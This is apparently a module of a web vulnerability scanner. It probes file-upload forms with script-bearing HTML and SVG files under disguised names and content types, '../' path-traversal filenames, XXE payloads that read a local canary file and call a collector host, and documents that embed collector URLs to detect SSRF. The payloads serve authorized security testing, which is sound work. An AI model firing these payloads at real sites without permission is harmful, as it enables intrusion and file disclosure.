"""Files sent straight to upload requests: active content, names with folders, XML."""

import posixpath
import re
import secrets
from html import unescape
from urllib.parse import unquote, urljoin, urlsplit

from .client import Response
from .engine import COLLECTOR, clone
from .injection import cut
from .surface import DANGER, PNG

FOLDERS = ("uploads", "upload", "files", "media", "static/uploads", "static", "public/uploads", "public", "images")
# (name, type we claim, what is inside)
ACTIVE = (("{t}.html", "text/html", "html"), ("{t}.svg", "image/svg+xml", "svg"), ("{t}.html", "image/png", "html"),
          ("{t}.png.html", "image/png", "html"), ("{t}.HTML", "text/html", "html"),
          ("{t}.htm", "text/plain", "html"), ("{t}.html\0.png", "image/png", "html"),
          ("{t}.xhtml", "application/xhtml+xml", "xhtml"))
XHTML = "http://www.w3.org/1999/xhtml"
INSIDE = {"html": "<h1>{t}</h1><script>alert('{t}')</script>",
          "svg": "<svg xmlns=\"http://www.w3.org/2000/svg\"><text>{t}</text><script>alert('{t}')</script></svg>",
          "xhtml": f"<html xmlns=\"{XHTML}\"><body>{{t}}<script>alert('{{t}}')</script></body></html>"}


def put(scan, r, name, ctype, content):
    q = clone(r, {k: v for k, v in (r.body or {}).items() if not DANGER.search(k)})  # "remove the picture"
    q.files = {k: (name, ctype, content) for k in r.files}
    q.body.update({k: "10000000" for k in q.body if k.lower() == "max_file_size"})  # only a hint from the page
    return q, q.send(scan.client, scan.me())


def links(r, answer, t):
    """Addresses in the answer that carry the name we gave, or look like a new file."""
    out, text = [], (answer.text + " " + answer.header("location")).replace("\\/", "/")
    base = r.build()[1].split("?")[0]
    for x in re.findall(r"""[^\s"'<>()=,]{4,300}""", text):
        x = unquote(x.split("://", 1)[-1].partition("/")[2]) if "://" in x else x
        x = re.search(r"[!-~]*$", x).group() or x  # "저장된 곳：uploads/a.png" has no space before the address
        if t in x or re.search(r"[/\w-]{8,}\.\w{3,5}$", x):
            x = x[x.find("/"):] if ":" in x.split("/")[0] else x
            out += [urljoin(base, x), "/" + x.lstrip("/"), base.rstrip("/") + "/" + x.lstrip("/")]
    root = "/" + base.split("/")[1] if base.count("/") > 1 else ""
    names = {posixpath.basename(urlsplit(x).path) for x in out if t in x} or {t}
    for n in names:
        out += [f"{b}/{d}/{n}" for b in dict.fromkeys(("", root)) for d in FOLDERS]
    return [x for x in dict.fromkeys(out) if not re.search(r"[\s\0]", x)][:40]


def fetch(scan, r, answer, t):
    if answer.status in (302, 303):  # the new picture is on the page we are sent to
        to = urljoin(scan.client.base + r.build()[1], answer.header("location"))
        if to.startswith(scan.client.base + "/"):
            page = scan.client.send("GET", to[len(scan.client.base):], scan.me())
            answer = Response(answer.status, answer.headers, answer.body + page.body, answer.seconds)
    for link in links(r, answer, t):
        a = scan.client.send("GET", link, scan.me())
        if a.ok and t in a.text and a.text != answer.text:
            return link, a
    return "", None


def one(scan, r):
    where = f"{r.key} [파일:{', '.join(r.files)}]"
    if not r.writes or scan.baseline(r).status in (0, 401, 403, 404, 405):
        return
    xml(scan, r, where)  # an importer may take XML and refuse the picture below
    plain = "rp" + secrets.token_hex(5)
    if not any(put(scan, r, f"{plain}.{ext}", ctype, body)[1].status < 400 for ext, ctype, body in (
            ("png", "image/png", PNG), ("txt", "text/plain", b"rp"), ("xml", "text/xml", b"<r/>"),
            ("csv", "text/csv", b"a,b"), ("json", "application/json", b"[]"), ("pdf", "application/pdf", b"%PDF-1.4"))):
        return
    scan.mark("upload-active", where)
    for name, ctype, kind in ACTIVE:
        t = "rp" + secrets.token_hex(5)
        q, a = put(scan, r, name.format(t=t), ctype, INSIDE[kind].format(t=t).encode())
        if a.status not in range(200, 400):
            continue
        link, page = fetch(scan, r, a, t)
        if not link or not re.search(r"html|xml|svg", page.kind) or \
                "attachment" in page.header("content-disposition"):
            continue
        ran, shot = scan.browser.script_runs(link, t, scan.me())
        if ran:
            scan.found("upload-active", where, f"올린 파일 `{name.format(t=t)}`이 `{link}`에서 이 서비스의 페이지로 "
                       "열리고 스크립트가 실행됐습니다.", q.show(session=scan.me()) + f"\n\nGET {link}", shot=shot)
            break
    folder(scan, r, where)


def folder(scan, r, where):
    """A harmless text file whose name asks for the folder above."""
    for ext, ctype in (("png", "image/png"), ("txt", "text/plain"), ("xml", "text/xml")):
        a, b = ("rp" + secrets.token_hex(5) for _ in range(2))
        _, normal = put(scan, r, f"{a}.{ext}", ctype, a.encode())
        link, _ = fetch(scan, r, normal, a)
        if not link:
            continue
        scan.mark("upload-path", where)
        home = posixpath.dirname(link)
        up = posixpath.dirname(home)
        q, _ = put(scan, r, f"../{b}.{ext}", ctype, b.encode())
        for path in dict.fromkeys((f"{up.rstrip('/')}/{b}.{ext}",)):
            got = scan.client.send("GET", path, scan.me())
            inside = scan.client.send("GET", f"{home}/{b}.{ext}", scan.me())
            if got.ok and got.text.strip() == b and not (inside.ok and b in inside.text):
                scan.found("upload-path", where, f"이름을 `../{b}.{ext}`로 바꿔 올리자 원래 폴더 `{home}`이 아니라 "
                           f"`{path}`에 저장됐습니다.", q.show(session=scan.me()) + f"\n\nGET {path}")
        return


HTML = set("html head body div span p table thead tbody tr td th ul ol li form a b i u h1 h2 h3 h4 pre code textarea "  # noqa: SIM905
           "select option label button nav header footer section article main script style title small strong em".split())


def sample(scan, r):
    """An example of the XML it wants, if the page of the form shows one."""
    text = unescape(scan.client.send("GET", r.page, scan.me()).text) if r.page else ""
    for m in re.finditer(r"<([A-Za-z][\w-]*)>\s*<([A-Za-z][\w-]*)>", text):
        end = text.find(f"</{m.group(1)}>", m.end())
        if m.group(1).lower() not in HTML and m.group(2).lower() not in HTML and m.end() < end < m.end() + 4000:
            return m.group(1), text[m.start():end] + f"</{m.group(1)}>"
    return None


def xml_like(scan, r, where):
    """The example with our file in every field; what was imported shows up on a page."""
    found = sample(scan, r)
    if not found:
        return
    root, text = found
    body = f'<!DOCTYPE {root} [<!ENTITY f SYSTEM "file://{scan.canary["text_path"]}">]>' + re.sub(
        r">([^<>]*[^<>\s][^<>]*)</", ">&f;</", text)
    for ctype in ("text/xml", "application/xml"):
        q, a = put(scan, r, "rp.xml", ctype, body.encode())
        to = urljoin(r.build()[1], urlsplit(a.header("location")).path) if a.header("location") else ""
        for page in dict.fromkeys(x for x in (None, to, r.page) if x != ""):
            got = scan.client.send("GET", page, scan.me()) if page else a
            if scan.canary["secret"] in got.text:
                scan.found("xxe", where, "올린 XML이 가리킨 시험용 파일의 내용이 " + (f"`{page}` 화면에" if page else "응답에")
                           + " 나왔습니다.", q.show(session=scan.me()), cut(got.text, scan.canary["secret"]))
                return


def xml(scan, r, where):
    scan.mark("xxe", where)
    xml_like(scan, r, where)
    file = scan.canary["text_path"]
    for name, ctype, root in (("rp.xml", "application/xml", "r"), ("rp.xml", "text/xml", "r"), ("rp.svg", "image/svg+xml", "svg")):
        t = scan.token("xxe", where, "올린 XML이 가리킨 주소로 대상 서버가 요청을 보냈습니다.", "")
        body = (f'<?xml version="1.0"?><!DOCTYPE {root} [<!ENTITY f SYSTEM "file://{file}">'
                f'<!ENTITY h SYSTEM "{COLLECTOR}/{t}">]><{root}><a>&f;</a><b>&h;</b></{root}>')
        q, a = put(scan, r, name, ctype, body.encode())
        scan.pending[t] = (*scan.pending[t][:3], q.show(session=scan.me()), "")
        if scan.canary["secret"] in a.text:
            scan.found("xxe", where, "올린 XML이 가리킨 시험용 파일의 내용이 응답에 나왔습니다.",
                       q.show(session=scan.me()), a.text[:800])
            return


DOCUMENTS = (("rp.html", "text/html", '<html><head><link rel="stylesheet" href="{u}c"></head><body><img src="{u}i">rp</body></html>'),
             ("rp.md", "text/markdown", '# rp\n\n![rp]({u}m)\n\n<img src="{u}i">\n'),
             ("rp.svg", "image/svg+xml", '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><image width="9" height="9" href="{u}h" xlink:href="{u}x"/></svg>'))


def document(scan, r):
    """A document that names a picture somewhere else: a program that turns it into another format may fetch it."""
    where = f"{r.key} [파일:{', '.join(r.files)}]"
    if not r.writes or scan.baseline(r).status in (401, 403, 404, 405):
        return
    scan.mark("ssrf", where)
    for name, ctype, text in DOCUMENTS:
        t = scan.token("ssrf", where, f"올린 문서 `{name}`에 적어 둔 그림 주소로 대상 서버가 요청을 보냈습니다.", "")
        q, _ = put(scan, r, name, ctype, text.replace("{u}", f"{COLLECTOR}/{t}?").encode())
        scan.pending[t] = (*scan.pending[t][:3], q.show(session=scan.me()), "")


def run(scan):
    if "write" in scan.deny:
        return
    scan.each_page(one, [r for r in scan.safe() if r.files][:40])
    scan.collect()
